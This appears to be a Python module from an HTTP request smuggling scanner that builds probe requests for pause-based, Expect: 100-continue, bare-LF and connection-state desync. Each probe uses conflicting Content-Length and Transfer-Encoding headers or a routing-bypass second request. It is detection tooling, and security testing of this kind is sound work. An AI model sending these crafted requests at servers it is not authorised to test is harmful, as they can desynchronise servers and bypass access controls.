"""Class F: advanced / connection-oriented smuggling (mostly level 3).

  - pause-based desync   : split the send and pause mid-request to expose a
                           read-timeout-driven desync
  - Expect: 100-continue : CL/TE mismatch combined with an Expect header that
                           some servers mishandle
  - connection-state     : first-request routing / validation-bypass on a reused
                           connection (reported as info for manual review)
  - bare-LF framing       : line-ending desync (LF-only header terminators)

Client-side desync (CSD) is intentionally omitted: it needs a victim browser
and cannot be meaningfully driven from a CLI. We emit the server-side precursor
(CL.0 on a reflecting endpoint) instead, which lives in techniques.py.
"""
from __future__ import annotations

from .core import CRLF
from .mutations import le_bare_lf
from .techniques import BuildCtx, Probe, _raw, _smuggled_prefix, _victim


def pause_based(ctx: BuildCtx, level: int) -> Probe:
    body = b"1\r\nZ\r\nQ"
    raw_lines = [b"Content-Length: 4", b"Transfer-Encoding: chunked"]
    primary = _raw(ctx.outer_method, ctx.path, ctx.host, raw_lines, body,
                   extra_headers=ctx.outer_headers)
    # Pause right after the header terminator so a vulnerable back-end that has
    # already been handed the headers stalls on the (never-finished) chunk body.
    split = primary.index(b"\r\n\r\n") + 4
    return Probe(
        name="pause-based desync", cls="PAUSE", level=level, kind="timing",
        primary=primary, pause_after=split, pause_secs=2.0,
        description="read-timeout driven desync: headers flushed, body withheld",
    )


def expect_100(ctx: BuildCtx, level: int) -> Probe:
    body = b"1\r\nZ\r\nQ"
    raw_lines = [b"Content-Length: 4",
                 b"Transfer-Encoding: chunked",
                 b"Expect: 100-continue"]
    primary = _raw(ctx.outer_method, ctx.path, ctx.host, raw_lines, body,
                   extra_headers=ctx.outer_headers)
    return Probe(
        name="Expect: 100-continue CL.TE", cls="EXPECT", level=level, kind="timing",
        primary=primary, mutation_key="te.plain",
        description="Expect handling can flip which hop honours TE",
    )


def connection_state(ctx: BuildCtx, level: int) -> Probe:
    # Request 1: innocuous. Request 2 (sent as the 'victim' on the same socket):
    # a request whose routing should differ (different Host / restricted path).
    first = _raw("GET", ctx.path, ctx.host, [], b"")
    second = _raw(ctx.smuggle_method, ctx.smuggle_path, ctx.host,
                  [b"Connection: keep-alive"], ctx.smuggle_body)
    return Probe(
        name="connection-state / first-request routing", cls="CONN-STATE",
        level=level, kind="info", primary=first, victim=second,
        needs_sticky=True,
        description="does the 2nd request on a reused socket bypass first-request "
                    "validation / routing? (compare responses manually)",
    )


def bare_lf(ctx: BuildCtx, level: int) -> Probe:
    body = b"1\r\nZ\r\nQ"
    raw_lines = [b"Content-Length: 4", b"Transfer-Encoding: chunked"]
    primary = _raw(ctx.outer_method, ctx.path, ctx.host, raw_lines, body,
                   extra_headers=ctx.outer_headers)
    primary = le_bare_lf(primary)  # LF-only terminators in the header section
    return Probe(
        name="bare-LF framing desync", cls="BARE-LF", level=level, kind="timing",
        primary=primary, mutation_key="le.bare_lf",
        description="hops disagree on whether bare LF terminates a header line",
    )


def build_advanced_probes(ctx: BuildCtx, level: int,
                          only: set[str] | None = None) -> list[Probe]:
    if level < 3:
        return []
    # Timing-stall probes (bare_lf / expect_100 / pause_based) removed: they
    # stall on hang_timeout and only ever reached 'suspicious', so they were slow
    # and noisy. Detection is the deterministic early-read + positional
    # differential now. connection_state is kept (it is an info probe, not timing).
    probes = [
        connection_state(ctx, level),
    ]
    if only:
        probes = [p for p in probes if p.cls in only]
    return probes
